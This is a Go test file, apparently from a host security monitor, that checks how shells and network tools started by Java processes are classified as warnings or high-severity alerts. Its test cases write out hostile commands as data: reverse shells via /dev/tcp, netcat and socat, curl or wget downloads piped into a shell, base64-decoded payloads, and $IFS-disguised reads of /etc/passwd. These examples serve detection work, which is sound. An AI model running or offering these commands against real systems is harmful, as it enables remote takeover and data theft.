package checks

import (
	"context"
	"fmt"
	"os"
	"path/filepath"
	"sort"
	"strconv"
	"strings"
	"sync"
	"testing"

	"github.com/pidginhost/csm/internal/alert"
	"github.com/pidginhost/csm/internal/config"
	"github.com/pidginhost/csm/internal/state"
)

// javaProc is one process in a fake /proc. A nil argv reads as an empty
// command line, which is what a zombie leaves.
type javaProc struct {
	exeErr error
	exe    string
	uid    int
	ppid   int
	comm   string
	argv   []string
}

type javaProcFS struct {
	mockOS
	procs  map[int]javaProc
	mu     sync.Mutex
	reads  []string
	onRead func(name string)
}

func withJavaProcs(t *testing.T, procs map[int]javaProc) *javaProcFS {
	t.Helper()
	fs := &javaProcFS{procs: procs}
	withMockOS(t, fs)
	return fs
}

func (f *javaProcFS) lookup(name string) (int, javaProc, bool) {
	f.mu.Lock()
	f.reads = append(f.reads, name)
	hook := f.onRead
	f.mu.Unlock()
	if hook != nil {
		hook(name)
	}
	rest, ok := strings.CutPrefix(name, "/proc/")
	if !ok {
		return 0, javaProc{}, false
	}
	id, _, _ := strings.Cut(rest, "/")
	pid, err := strconv.Atoi(id)
	if err != nil {
		return 0, javaProc{}, false
	}
	p, ok := f.procs[pid]
	return pid, p, ok
}

func (f *javaProcFS) ReadFile(name string) ([]byte, error) {
	pid, p, ok := f.lookup(name)
	if !ok {
		return nil, os.ErrNotExist
	}
	switch filepath.Base(name) {
	case "status":
		return fmt.Appendf(nil, "Name:\t%s\nPPid:\t%d\nUid:\t%d\t%d\t%d\t%d\n", p.comm, p.ppid, p.uid, p.uid, p.uid, p.uid), nil
	case "stat":
		return fmt.Appendf(nil, "%d (%s) S %d 0 0 0 -1 0", pid, p.comm, p.ppid), nil
	case "comm":
		return []byte(p.comm + "\n"), nil
	case "cmdline":
		if len(p.argv) == 0 {
			return []byte{}, nil
		}
		return []byte(strings.Join(p.argv, "\x00") + "\x00"), nil
	}
	return nil, os.ErrNotExist
}

func (f *javaProcFS) Readlink(name string) (string, error) {
	_, p, ok := f.lookup(name)
	if p.exeErr != nil {
		return "", p.exeErr
	}
	if !ok || filepath.Base(name) != "exe" || p.exe == "" {
		return "", os.ErrNotExist
	}
	return p.exe, nil
}

func (f *javaProcFS) Glob(pattern string) ([]string, error) {
	if pattern != "/proc/[0-9]*/exe" {
		return nil, nil
	}
	pids := make([]int, 0, len(f.procs))
	for pid := range f.procs {
		pids = append(pids, pid)
	}
	sort.Ints(pids)
	out := make([]string, 0, len(pids))
	for _, pid := range pids {
		out = append(out, "/proc/"+strconv.Itoa(pid)+"/exe")
	}
	return out, nil
}

// failingOS fails the test on any filesystem access.
type failingOS struct{ t *testing.T }

func (f failingOS) fail(op, name string) error {
	f.t.Errorf("%s(%q) on a path that must do no I/O", op, name)
	return os.ErrPermission
}
func (f failingOS) ReadFile(n string) ([]byte, error)                 { return nil, f.fail("ReadFile", n) }
func (f failingOS) ReadDir(n string) ([]os.DirEntry, error)           { return nil, f.fail("ReadDir", n) }
func (f failingOS) Stat(n string) (os.FileInfo, error)                { return nil, f.fail("Stat", n) }
func (f failingOS) Lstat(n string) (os.FileInfo, error)               { return nil, f.fail("Lstat", n) }
func (f failingOS) Readlink(n string) (string, error)                 { return "", f.fail("Readlink", n) }
func (f failingOS) Open(n string) (*os.File, error)                   { return nil, f.fail("Open", n) }
func (f failingOS) WriteFile(n string, _ []byte, _ os.FileMode) error { return f.fail("WriteFile", n) }
func (f failingOS) MkdirAll(n string, _ os.FileMode) error            { return f.fail("MkdirAll", n) }
func (f failingOS) Remove(n string) error                             { return f.fail("Remove", n) }
func (f failingOS) Glob(p string) ([]string, error)                   { return nil, f.fail("Glob", p) }

func argvBytes(argv []string) []byte {
	if argv == nil {
		return nil
	}
	return []byte(strings.Join(argv, "\x00") + "\x00")
}

// The exec event loop calls this for every non-root start, so it must stay
// pure string work.
func TestIsJavaChildCandidate(t *testing.T) {
	withMockOS(t, failingOS{t})
	cases := map[string]bool{
		"/bin/sh": true, "/usr/bin/bash": true, "sh": true, "/usr/bin/dash (deleted)": true, "/bin/rbash": true,
		"/bin/busybox":  true,
		"/usr/bin/curl": true, "/usr/bin/wget": true, "/usr/bin/wget2": true, "/usr/bin/nc": true,
		"/usr/bin/ncat": true, "/usr/bin/nc.openbsd": true, "/usr/bin/socat": true, "/usr/bin/telnet": true,
		"/usr/bin/telnet.netkit": true, "/usr/bin/inetutils-telnet": true, "/usr/bin/tftp": true,
		"/usr/lib/jvm/java-17-openjdk/lib/jspawnhelper": false, "/usr/bin/java": false, "java": false,
		"/usr/bin/git": false, "/usr/bin/python3": false, "/usr/bin/php": false,
		"/usr/bin/curl-config": false, "/tmp/sh.bak": false, "": false,
	}
	for program, want := range cases {
		if got := IsJavaChildCandidate(program); got != want {
			t.Errorf("IsJavaChildCandidate(%q) = %t, want %t", program, got, want)
		}
	}
}

func TestBusyboxApplet(t *testing.T) {
	cases := []struct {
		in     string
		applet string
		ok     bool
	}{
		{"sh\x00-c", "sh", true},
		{"-sh\x00", "sh", true},
		{"busybox\x00busybox\x00nc\x00", "nc", true},
		{"/bin/busybox\x00wget\x00http://192.0.2.10/x\x00", "wget", true},
		{"busybox", "", false},
		{"busybox\x00", "", false},
	}
	for _, tc := range cases {
		applet, _, ok := busyboxApplet([]byte(tc.in))
		if applet != tc.applet || ok != tc.ok {
			t.Errorf("busyboxApplet(%q) = %q, %t; want %q, %t", tc.in, applet, ok, tc.applet, tc.ok)
		}
	}
	if _, rest, _ := busyboxApplet([]byte("busybox\x00wget\x00-q\x00http://192.0.2.10/x\x00")); rest != "-q\x00http://192.0.2.10/x\x00" {
		t.Errorf("arguments after the applet = %q", rest)
	}
}

func TestJavaChildVerdict(t *testing.T) {
	const none = alert.Severity(-1)
	cases := []struct {
		program string
		argv    []string
		sev     alert.Severity
		class   string
		reason  string
	}{
		{"/bin/sh", []string{"sh", "-c", "cat <<'DOC'\ncurl --version\nDOC"}, alert.Warning, "shell", ""},
		{"/bin/sh", []string{"sh", "-c", "cat <<DOC\ncurl --version\nDOC\nwget --version"}, alert.High, "tool:wget", "command runs wget"},
		{"/bin/sh", []string{"sh", "-c", "cat <<DOC\n$(curl --version)\nDOC"}, alert.High, "tool:curl", "command runs curl"},
		{"/bin/sh", []string{"sh", "-c", "sh <<'DOC'\nid\nDOC"}, alert.High, "payload", javaReadsInput},
		{"/bin/sh", []string{"sh", "-c", `LANG="C" curl --version`}, alert.High, "tool:curl", "command runs curl"},
		{"/bin/sh", []string{"sh", "-c", `eval 'curl --version'`}, alert.High, "tool:curl", "command runs curl"},
		{"/bin/sh", []string{"sh", "-c", `cat${IFS:- }./input`}, alert.High, "payload", "disguised command ($IFS)"},
		{"/bin/sh", []string{"sh", "-c", "bash < ./setup.sh"}, alert.Warning, "shell", ""},
		{"/bin/sh", []string{"sh", "-c", "printf ready | bash<./setup.sh"}, alert.Warning, "shell", ""},
		{"/bin/sh", []string{"sh", "-c", "echo $a$IFS$b"}, alert.Warning, "shell", ""},
		{"/bin/sh", []string{"sh", "-c", "$a$IFS$b"}, alert.Warning, "shell", ""},
		{"/bin/sh", []string{"sh", "-c", `printf '%s' 'literal | bash' # status; curl`}, alert.Warning, "shell", ""},
		{"/bin/sh", []string{"sh", "-c", `echo 'cat${IFS}/tmp' "$(curl --version)"`}, alert.High, "tool:curl", "command runs curl"},
		{"/bin/sh", []string{"sh", "-c", `sh -c 'echo ok' curl`}, alert.Warning, "shell", ""},
		{"/bin/sh", []string{"sh", "-c", `echo ok # build; wget`}, alert.Warning, "shell", ""},
		{"/bin/bash", []string{"bash", "--version"}, alert.Warning, "shell", ""},
		{"/bin/bash", []string{"bash", "-i", "./setup.sh"}, alert.Warning, "shell", ""},
		{"/bin/sh", []string{"sh", ""}, alert.Warning, "shell", ""},
		{"/bin/sh", []string{"sh", "-c", "echo ok", "/dev/tcp/example"}, alert.Warning, "shell", ""},
		{"/bin/sh", []string{"sh", "-c", "printf '%s' gsocket"}, alert.Warning, "shell", ""},
		{"/bin/bash", []string{"bash", "-c", `echo '{curl,wget}'`}, alert.Warning, "shell", ""},
		{"/bin/sh", []string{"sh", "-c", "curl>/dev/null"}, alert.High, "tool:curl", "command runs curl"},
		{"/bin/sh", []string{"sh", "-c", "id"}, alert.Warning, "shell", ""},
		{"/bin/sh", nil, alert.Warning, "shell", ""},
		{"/bin/bash", []string{"bash", "-c", "bash -i >& /dev/tcp/192.0.2.10/4444 0>&1"}, alert.High, "payload", "network redirect /dev/tcp"},
		{"/bin/bash", []string{"bash", "-c", "exec 5<>/dev/udp/192.0.2.10/53"}, alert.High, "payload", "network redirect /dev/udp"},
		{"/bin/sh", []string{"sh", "-c", "nc -e /bin/sh 192.0.2.10 4444"}, alert.High, "payload", "netcat runs a program"},
		{"/bin/sh", []string{"sh", "-c", "curl -s http://192.0.2.10/a.sh | sh"}, alert.High, "payload", "code piped into sh"},
		{"/bin/sh", []string{"sh", "-c", "curl -s -o /var/tmp/a http://192.0.2.10/a"}, alert.High, "tool:curl", "command runs curl"},
		{"/bin/sh", []string{"sh", "-c", "{curl,-s,http://192.0.2.10/a}"}, alert.High, "payload", "disguised command (brace list)"},
		{"/bin/sh", []string{"sh", "-c", "wget -nc http://192.0.2.10/x"}, alert.High, "tool:wget", "command runs wget"},
		{"/bin/sh", []string{"sh", "-c", "echo done -nc"}, alert.Warning, "shell", ""},
		{"/bin/bash", []string{"bash", "-c", "{echo,aGVsbG8=}|{base64,-d}|{bash,-i}"}, alert.High, "payload", "code piped into bash"},
		{"/bin/bash", []string{"bash", "-c", "echo aGVsbG8= | base64 -d | bash"}, alert.High, "payload", "code piped into bash"},
		// A wrapper that runs the next command, by name or path, does not
		// hide the shell after it.
		{"/bin/bash", []string{"bash", "-c", "echo aGVsbG8=|base64 -d|/usr/bin/env bash"}, alert.High, "payload", "code piped into bash"},
		{"/bin/bash", []string{"bash", "-c", "echo aGVsbG8=|base64 -d|env -i sh"}, alert.High, "payload", "code piped into sh"},
		{"/bin/bash", []string{"bash", "-c", "echo aGVsbG8=|base64 -d|env -u HOME PATH=/bin bash"}, alert.High, "payload", "code piped into bash"},
		{"/bin/bash", []string{"bash", "-c", "echo aGVsbG8=|base64 -d|env - bash"}, alert.High, "payload", "code piped into bash"},
		{"/bin/bash", []string{"bash", "-c", "echo aGVsbG8=|base64 -d|setsid -f bash"}, alert.High, "payload", "code piped into bash"},
		{"/bin/bash", []string{"bash", "-c", "echo aGVsbG8=|base64 -d|timeout 60 bash"}, alert.High, "payload", "code piped into bash"},
		{"/bin/bash", []string{"bash", "-c", "echo aGVsbG8=|base64 -d|timeout -s KILL -- 60 bash"}, alert.High, "payload", "code piped into bash"},
		{"/bin/bash", []string{"bash", "-c", "echo aGVsbG8=|base64 -d|nice -n 5 /usr/bin/nohup bash"}, alert.High, "payload", "code piped into bash"},
		{"/bin/bash", []string{"bash", "-c", "echo aGVsbG8=|base64 -d|exec -a worker bash"}, alert.High, "payload", "code piped into bash"},
		{"/bin/bash", []string{"bash", "-c", "echo aGVsbG8=|base64 -d|bash /dev/stdin"}, alert.High, "payload", "code piped into bash"},
		{"/bin/bash", []string{"bash", "/dev/stdin"}, alert.High, "payload", "shell reads its commands from the Java process"},
		{"/bin/sh", []string{"sh", "-c", "timeout 600 make test"}, alert.Warning, "shell", ""},
		{"/bin/sh", []string{"sh", "-c", "env -i PATH=/usr/bin nice -n 10 make"}, alert.Warning, "shell", ""},
		{"/bin/sh", []string{"sh", "-c", "echo aGVsbG8= | base64 -d | timeout 5 tee out.bin"}, alert.Warning, "shell", ""},
		{"/bin/bash", []string{"bash", "-c", "echo aGVsbG8= | base64 -d > ks.jks"}, alert.Warning, "shell", ""},
		{"/bin/bash", []string{"bash", "-c", "echo aGVsbG8= | base64 -d > key && bash deploy.sh"}, alert.Warning, "shell", ""},
		{"/bin/sh", []string{"sh", "-c", "cat${IFS}/etc/passwd"}, alert.High, "payload", "disguised command ($IFS)"},
		{"/bin/sh", []string{"sh", "-c", "cat$IFS$9/etc/passwd"}, alert.High, "payload", "disguised command ($IFS)"},
		{"/bin/sh", []string{"sh", "-c", `OLDIFS="$IFS"; make`}, alert.Warning, "shell", ""},
		{"/bin/sh", []string{"sh", "-c", "cu''rl http://192.0.2.10/x"}, alert.High, "tool:curl", "command runs curl"},
		{"/bin/sh", []string{"sh"}, alert.High, "payload", "shell reads its commands from the Java process"},
		{"/bin/sh", []string{"/bin/sh"}, alert.High, "payload", "shell reads its commands from the Java process"},
		{"/bin/bash", []string{"bash", "-i"}, alert.High, "payload", "shell reads its commands from the Java process"},
		{"/bin/bash", []string{"bash", "-s"}, alert.High, "payload", "shell reads its commands from the Java process"},
		{"/bin/sh", []string{"sh", "-c", "bash"}, alert.High, "payload", "shell reads its commands from the Java process"},
		{"/bin/sh", []string{"sh", "-c", "-i", "bash"}, alert.High, "payload", "shell reads its commands from the Java process"},
		{"/bin/sh", []string{"sh", "-c", "exec bash 2>&1"}, alert.High, "payload", "shell reads its commands from the Java process"},
		{"/bin/sh", []string{"sh", "./build.sh"}, alert.Warning, "shell", ""},
		{"/bin/sh", []string{"sh", "-xe", "/var/lib/build/script.sh"}, alert.Warning, "shell", ""},
		{"/bin/sh", []string{"sh", "-ec", "make"}, alert.Warning, "shell", ""},
		{"/bin/bash", []string{"bash", "-o", "pipefail", "-c", "curl -s http://192.0.2.10/a | sh"}, alert.High, "payload", "code piped into sh"},
		// An o or O anywhere in an option cluster takes the next word.
		{"/bin/bash", []string{"bash", "-eo", "pipefail", "-c", "echo aGVsbG8= | base64 -d | bash"}, alert.High, "payload", "code piped into bash"},
		{"/bin/bash", []string{"bash", "-euo", "pipefail", "-c", "{echo,aGVsbG8=}|{base64,-d}|{bash,-i}"}, alert.High, "payload", "code piped into bash"},
		{"/bin/bash", []string{"bash", "-xO", "extglob", "-c", "curl -s http://192.0.2.10/a | sh"}, alert.High, "payload", "code piped into sh"},
		{"/bin/bash", []string{"bash", "-oo", "pipefail", "errexit", "-c", "echo aGVsbG8= | base64 -d | bash"}, alert.High, "payload", "code piped into bash"},
		{"/bin/sh", []string{"sh", "-c", "curl -s http://192.0.2.10/a | bash -eo pipefail"}, alert.High, "payload", "code piped into bash"},
		{"/bin/bash", []string{"bash", "-eo", "pipefail"}, alert.High, "payload", "shell reads its commands from the Java process"},
		{"/bin/bash", []string{"bash", "-euo", "pipefail", "-c", "make"}, alert.Warning, "shell", ""},
		{"/bin/bash", []string{"bash", "-eo", "pipefail", "./build.sh"}, alert.Warning, "shell", ""},
		{"/bin/sh", []string{"sh", "-c", "npm run build && rsync -e 'ssh -p 2222' -az dist/ deploy@198.51.100.4:/srv/app"}, alert.Warning, "shell", ""},
		{"/bin/sh", []string{"sh", "-c", "git fetch --tags && git log --reverse --oneline"}, alert.Warning, "shell", ""},
		{"/bin/sh", []string{"sh", "-c", "cd /var/lib/jenkins/workspace/nginx-reverse-proxy && make"}, alert.Warning, "shell", ""},
		{"/bin/bash", []string{"bash", "-ic", "nvm use 18 && npm ci"}, alert.Warning, "shell", ""},
		{"/bin/bash", []string{"bash", "-i", "-c", "nvm use 18"}, alert.Warning, "shell", ""},
		{"/bin/sh", []string{"sh", "-c", "cd /home/u/build/wget && make"}, alert.Warning, "shell", ""},
		{"/bin/sh", []string{"sh", "-c", "cd /var/lib/jenkins/workspace/curl@tmp && make"}, alert.Warning, "shell", ""},
		{"/bin/sh", []string{"sh", "-c", "/usr/bin/curl -s http://192.0.2.10/x"}, alert.High, "tool:curl", "command runs curl"},
		// A tool counts where the script runs it, not where it only names it.
		{"/bin/sh", []string{"sh", "-c", "command -v curl >/dev/null || exit 1"}, alert.Warning, "shell", ""},
		{"/bin/sh", []string{"sh", "-c", "apt-get install -y wget"}, alert.Warning, "shell", ""},
		{"/bin/sh", []string{"sh", "-c", `NC='\033[0m'; echo "done${NC}"`}, alert.Warning, "shell", ""},
		{"/bin/sh", []string{"sh", "-c", "git commit -m 'drop telnet fallback'"}, alert.Warning, "shell", ""},
		{"/bin/sh", []string{"sh", "-c", "cd /tmp && wget -q http://192.0.2.10/x && chmod +x x && ./x"}, alert.High, "tool:wget", "command runs wget"},
		{"/bin/sh", []string{"sh", "-c", "x=$(curl -s http://192.0.2.10/c); echo $x"}, alert.High, "tool:curl", "command runs curl"},
		{"/bin/sh", []string{"sh", "-c", "timeout 10 /usr/bin//curl -so /tmp/x http://192.0.2.10/x; chmod +x /tmp/x; /tmp/x"}, alert.High, "tool:curl", "command runs curl"},
		{"/bin/sh", []string{"sh", "-c", "/usr/bin/./wget -q http://192.0.2.10/x"}, alert.High, "tool:wget", "command runs wget"},
		{"/bin/sh", []string{"sh", "-c", "busybox wget http://192.0.2.10/x"}, alert.High, "tool:wget", "command runs wget"},
		{"/bin/sh", []string{"sh", "-c", "bash -c 'curl -so /tmp/x http://192.0.2.10/x; chmod +x /tmp/x; /tmp/x'"}, alert.High, "tool:curl", "command runs curl"},
		{"/bin/sh", []string{"sh", "-c", "bash -c 'nc -e /bin/sh 192.0.2.10 4444'"}, alert.High, "payload", "netcat runs a program"},
		{"/bin/sh", []string{"sh", "-c", "sh -c 'sh -c \"sh -c id\"'"}, alert.Warning, "shell", ""},
		{"/bin/sh", []string{"sh", "-c", "if true; then nc -e /bin/sh 192.0.2.10 4444; fi"}, alert.High, "payload", "netcat runs a program"},
		{"/bin/sh", []string{"sh", "-c", "socat tcp:192.0.2.10:4444 EXEC:'bash -li'"}, alert.High, "payload", "socat runs a program"},
		{"/bin/sh", []string{"sh", "-c", "./gsocket-installer"}, alert.High, "payload", "reverse shell tool gsocket"},
		{"/usr/bin/curl", []string{"curl", "-O", "http://192.0.2.10/x"}, alert.High, "tool:curl", "network tool curl"},
		{"/usr/bin/curl", nil, alert.High, "tool:curl", "network tool curl"},
		{"/usr/bin/nc.openbsd", nil, alert.High, "tool:nc", "network tool nc.openbsd"},
		{"/usr/bin/ncat", []string{"ncat", "192.0.2.10", "4444", "-e", "/bin/sh"}, alert.High, "payload", "netcat runs a program"},
		{"/usr/bin/socat", []string{"socat", "tcp:192.0.2.10:4444", "exec:bash"}, alert.High, "payload", "socat runs a program"},
		{"/usr/bin/socat", []string{"socat", "tcp:192.0.2.10:4444", "SYSTEM:bash"}, alert.High, "payload", "socat runs a program"},
		// -c runs a command in ncat and netcat-traditional, and an e or c in
		// an option cluster takes the next word unless a value option comes
		// first: -nlvpe gives -p the value e.
		{"/bin/sh", []string{"sh", "-c", "nc -c /bin/sh 192.0.2.10 4444"}, alert.High, "payload", "netcat runs a program"},
		{"/usr/bin/ncat", []string{"ncat", "192.0.2.10", "4444", "-c", "sh"}, alert.High, "payload", "netcat runs a program"},
		{"/usr/bin/ncat", []string{"ncat", "192.0.2.10", "4444", "--lua-exec=x.lua"}, alert.High, "payload", "netcat runs a program"},
		{"/usr/bin/nc.traditional", []string{"nc", "-nve", "/bin/sh", "192.0.2.10", "4444"}, alert.High, "payload", "netcat runs a program"},
		{"/bin/sh", []string{"sh", "-c", "nc -nvc/bin/sh 192.0.2.10 4444"}, alert.High, "payload", "netcat runs a program"},
		{"/bin/sh", []string{"sh", "-c", "nc -lvnp 4444 -e /bin/sh"}, alert.High, "payload", "netcat runs a program"},
		{"/usr/bin/nc", []string{"nc", "-nlvpe", "4444"}, alert.High, "tool:nc", "network tool nc"},
		{"/usr/bin/nc", []string{"nc", "-C", "192.0.2.10", "25"}, alert.High, "tool:nc", "network tool nc"},
		{"/usr/bin/nc", []string{"nc", "-Xconnect", "-xproxy.example:3128", "192.0.2.10", "80"}, alert.High, "tool:nc", "network tool nc"},
		{"/usr/bin/nc", []string{"nc", "-zvw5", "192.0.2.10", "22"}, alert.High, "tool:nc", "network tool nc"},
		{"/usr/bin/wget2", nil, alert.High, "tool:wget", "network tool wget2"},
		{"/usr/bin/telnet.netkit", nil, alert.High, "tool:telnet", "network tool telnet.netkit"},
		{"/usr/bin/tftp", nil, alert.High, "tool:tftp", "network tool tftp"},
		{"/usr/bin/dash", []string{"sh", "-c", "id"}, alert.Warning, "shell", ""},
		{"/bin/rbash", []string{"rbash", "-c", "curl -s http://192.0.2.10/a"}, alert.High, "tool:curl", "command runs curl"},
		{"/bin/busybox", []string{"sh", "-c", "id"}, alert.Warning, "shell", ""},
		{"/bin/busybox", []string{"busybox", "wget", "http://192.0.2.10/x"}, alert.High, "tool:wget", "network tool wget"},
		{"/bin/busybox", []string{"busybox", "sh"}, alert.High, "payload", "shell reads its commands from the Java process"},
		{"/bin/busybox", []string{"busybox", "sh", "-c", "wget http://192.0.2.10/x"}, alert.High, "tool:wget", "command runs wget"},
		{"/bin/busybox", []string{"busybox", "ls"}, none, "", ""},
		{"/bin/busybox", nil, alert.Warning, "shell", ""},
		{"/usr/bin/git", []string{"git", "fetch"}, none, "", ""},
		{"/usr/lib/jvm/java-17-openjdk/lib/jspawnhelper", nil, none, "", ""},
	}
	for _, tc := range cases {
		name := tc.program + " " + strings.Join(tc.argv, " ")
		v, ok := javaChildVerdict(tc.program, argvBytes(tc.argv))
		if tc.sev == none {
			if ok {
				t.Errorf("%s: verdict %+v, want none", name, v)
			}
			continue
		}
		if !ok {
			t.Errorf("%s: no verdict, want %s %s", name, tc.sev, tc.class)
			continue
		}
		if v.severity != tc.sev || v.class != tc.class || (tc.reason != "" && v.reason != tc.reason) {
			t.Errorf("%s: verdict %s %s %q, want %s %s %q", name, v.severity, v.class, v.reason, tc.sev, tc.class, tc.reason)
		}
		if (v.severity == alert.High) != (v.reason != "") {
			t.Errorf("%s: severity %s with reason %q; only High findings carry a reason", name, v.severity, v.reason)
		}
	}
}

const (
	testJVMExe    = "/usr/lib/jvm/java-17-openjdk/bin/java"
	testJVMThread = "http-nio-8080-e"
)

func javaTestProcs(child javaProc) map[int]javaProc {
	procs := map[int]javaProc{4000: {exe: testJVMExe, uid: 1001, ppid: 1, comm: "java", argv: []string{"java", "-jar", "app.jar"}}}
	if child.exe != "" {
		procs[4100] = child
	}
	return procs
}

func TestInspectJavaChild(t *testing.T) {
	// The name keys suppressions, dismissals and API filters.
	if JavaSpawnedShellCheck != "java_spawned_shell" {
		t.Fatalf("check renamed to %q", JavaSpawnedShellCheck)
	}
	shellChild := javaProc{exe: "/usr/bin/dash", uid: 1001, ppid: 4000, comm: "sh", argv: []string{"sh", "-c", "id"}}
	shellStart := JavaChildStart{PID: 4100, PPID: 4000, UID: 1001, Program: "/bin/sh", Comm: "sh", Thread: testJVMThread}
	type want struct {
		sev      alert.Severity
		key      string
		message  string
		contains []string
		excludes []string
		lookups  int
	}
	// Unless a row sets cache, consulting the cache fails the test. noCache
	// passes no lookup at all.
	cases := []struct {
		name    string
		procs   map[int]javaProc
		start   JavaChildStart
		cache   bool
		cached  string
		noCache bool
		want    *want
	}{
		{name: "shell from live JVM", procs: javaTestProcs(shellChild), start: shellStart, want: &want{
			sev: alert.Warning, key: "uid:1001:shell", message: "Java process started a shell: /bin/sh (PID 4100)",
			contains: []string{"PID: 4100, UID: 1001, program: /bin/sh, cmdline: sh -c id", "Java process: PID 4000, exe: " + testJVMExe + ", thread: " + testJVMThread, "Build servers and some applications start shells"},
			excludes: []string{"Reason:"},
		}},
		{name: "JVM upgraded under it", procs: func() map[int]javaProc {
			p := javaTestProcs(shellChild)
			jvm := p[4000]
			jvm.exe = testJVMExe + " (deleted)"
			p[4000] = jvm
			return p
		}(), start: shellStart, want: &want{sev: alert.Warning, key: "uid:1001:shell", contains: []string{"exe: " + testJVMExe + ", thread"}, excludes: []string{"(deleted)"}}},
		{name: "parent not a JVM", procs: map[int]javaProc{
			4000: {exe: "/opt/cpanel/ea-php81/root/usr/sbin/php-fpm", uid: 1001, ppid: 1, comm: "php-fpm"},
			4100: shellChild,
		}, start: shellStart},
		{name: "near name", procs: map[int]javaProc{
			4000: {exe: "/opt/app/bin/java-launcher", uid: 1001, ppid: 1, comm: "java-launcher"},
			4100: shellChild,
		}, start: shellStart},
		{name: "unreadable live parent", procs: map[int]javaProc{4000: {exeErr: os.ErrPermission}, 4100: shellChild},
			start: shellStart, cached: testJVMExe},
		{name: "parent gone, cached JVM", procs: map[int]javaProc{4100: shellChild}, start: shellStart, cache: true, cached: "/usr/bin/java",
			want: &want{sev: alert.Warning, key: "uid:1001:shell", contains: []string{"exe: /usr/bin/java"}, lookups: 1}},
		{name: "parent gone, cached upgraded JVM", procs: map[int]javaProc{4100: shellChild}, start: shellStart, cache: true, cached: "/usr/bin/java (deleted)",
			want: &want{sev: alert.Warning, key: "uid:1001:shell", contains: []string{"exe: /usr/bin/java,"}, excludes: []string{"(deleted)"}, lookups: 1}},
		{name: "parent gone, no cache", procs: map[int]javaProc{4100: shellChild}, start: shellStart, noCache: true},
		{name: "parent gone, empty cache", procs: map[int]javaProc{4100: shellChild}, start: shellStart, cache: true},
		{name: "parent gone, cached non-JVM", procs: map[int]javaProc{4100: shellChild}, start: shellStart, cache: true, cached: "/usr/sbin/php-fpm"},
		{name: "stale cache loses", procs: map[int]javaProc{
			4000: {exe: "/opt/cpanel/ea-php81/root/usr/sbin/php-fpm", uid: 1001, ppid: 1, comm: "php-fpm"},
			4100: shellChild,
		}, start: shellStart, cached: "/usr/bin/java"},
		{name: "shell from root JVM", procs: map[int]javaProc{
			4000: {exe: testJVMExe, uid: 0, ppid: 1, comm: "java"},
			4100: {exe: "/usr/bin/dash", uid: 0, ppid: 4000, comm: "sh", argv: []string{"sh", "-c", "id"}},
		}, start: JavaChildStart{PID: 4100, PPID: 4000, UID: 0, Program: "/bin/sh", Comm: "sh", Thread: testJVMThread}, want: &want{
			sev: alert.Warning, key: "uid:0:shell", message: "Java process started a shell: /bin/sh (PID 4100)",
			contains: []string{"PID: 4100, UID: 0, program: /bin/sh, cmdline: sh -c id", "Java process: PID 4000, exe: " + testJVMExe},
		}},
		{name: "reverse shell from root JVM", procs: map[int]javaProc{
			4000: {exe: testJVMExe, uid: 0, ppid: 1, comm: "java"},
			4100: {exe: "/usr/bin/dash", uid: 0, ppid: 4000, comm: "sh", argv: []string{"sh", "-c", "bash -i >& /dev/tcp/192.0.2.10/4444 0>&1"}},
		}, start: JavaChildStart{PID: 4100, PPID: 4000, UID: 0, Program: "/bin/sh", Comm: "sh"},
			want: &want{sev: alert.High, key: "uid:0:payload", contains: []string{"Reason: network redirect /dev/tcp"}}},
		{name: "root JVM gone, cached", procs: map[int]javaProc{
			4100: {exe: "/usr/bin/dash", uid: 0, ppid: 4000, comm: "sh", argv: []string{"sh", "-c", "id"}},
		}, start: JavaChildStart{PID: 4100, PPID: 4000, UID: 0, Program: "/bin/sh", Comm: "sh"}, cache: true, cached: "/usr/bin/java",
			want: &want{sev: alert.Warning, key: "uid:0:shell", contains: []string{"UID: 0", "exe: /usr/bin/java"}, lookups: 1}},
		{name: "root start, parent not a JVM", procs: map[int]javaProc{
			4000: {exe: "/usr/sbin/crond", uid: 0, ppid: 1, comm: "crond"},
			4100: {exe: "/usr/bin/dash", uid: 0, ppid: 4000, comm: "sh", argv: []string{"sh", "-c", "id"}},
		}, start: JavaChildStart{PID: 4100, PPID: 4000, UID: 0, Program: "/bin/sh", Comm: "sh"}},
		{name: "live JVM resolved through launch alias", procs: javaTestProcs(shellChild),
			start: JavaChildStart{PID: 4100, PPID: 4000, UID: 0, Program: "/bin/sh", Comm: "sh", JVMAtExec: "/opt/launcher/java"},
			want:  &want{sev: alert.Warning, key: "uid:0:shell", contains: []string{"exe: " + testJVMExe}, excludes: []string{"/opt/launcher/java"}}},
		{name: "confirmed JVM exited before inspection", procs: map[int]javaProc{}, noCache: true,
			start: JavaChildStart{PID: 4100, PPID: 4000, UID: 0, Program: "/bin/sh", Comm: "sh", JVMAtExec: "java"},
			want:  &want{sev: alert.Warning, key: "uid:0:shell", contains: []string{"Java process: PID 4000, exe: java"}}},
		{name: "unknown child UID", procs: javaTestProcs(shellChild), start: JavaChildStart{PID: 4100, PPID: 4000, UID: -1, Program: "/bin/sh", Comm: "sh"}},
		{name: "init parent", procs: javaTestProcs(shellChild), start: JavaChildStart{PID: 4100, PPID: 1, UID: 1001, Program: "/bin/sh", Comm: "sh"}},
		{name: "not a candidate", procs: javaTestProcs(javaProc{exe: "/usr/bin/git", uid: 1001, ppid: 4000, comm: "git", argv: []string{"git", "fetch"}}),
			start: JavaChildStart{PID: 4100, PPID: 4000, UID: 1001, Program: "/usr/bin/git", Comm: "git"}},
		{name: "cut network tool name", procs: javaTestProcs(javaProc{exe: "/usr/bin/inetutils-telnet", uid: 1001, ppid: 4000, comm: "inetutils-telne", argv: []string{"telnet"}}),
			start: JavaChildStart{PID: 4100, PPID: 4000, UID: 1001, Program: "inetutils-telne", Comm: "inetutils-telne"},
			want:  &want{sev: alert.High, key: "uid:1001:tool:telnet", contains: []string{"program: /usr/bin/inetutils-telnet"}}},
		{name: "cut unrelated tool name", procs: javaTestProcs(javaProc{exe: "/usr/bin/inetutils-telnetd", uid: 1001, ppid: 4000, comm: "inetutils-telne", argv: []string{"telnetd"}}),
			start: JavaChildStart{PID: 4100, PPID: 4000, UID: 1001, Program: "inetutils-telne", Comm: "inetutils-telne"}},
		{name: "cut tool name with reused PID", procs: javaTestProcs(javaProc{exe: "/usr/bin/inetutils-telnet", uid: 1002, ppid: 4000, comm: "inetutils-telne", argv: []string{"telnet"}}),
			start: JavaChildStart{PID: 4100, PPID: 4000, UID: 1001, Program: "inetutils-telne", Comm: "inetutils-telne"}},
		{name: "PID reused by another account", procs: javaTestProcs(javaProc{exe: "/bin/sh", uid: 1002, ppid: 4000, comm: "sh", argv: []string{"sh", "-c", "echo other-account"}}),
			start: shellStart, want: &want{sev: alert.Warning, key: "uid:1001:shell", contains: []string{"cmdline: not captured"}, excludes: []string{"other-account"}}},
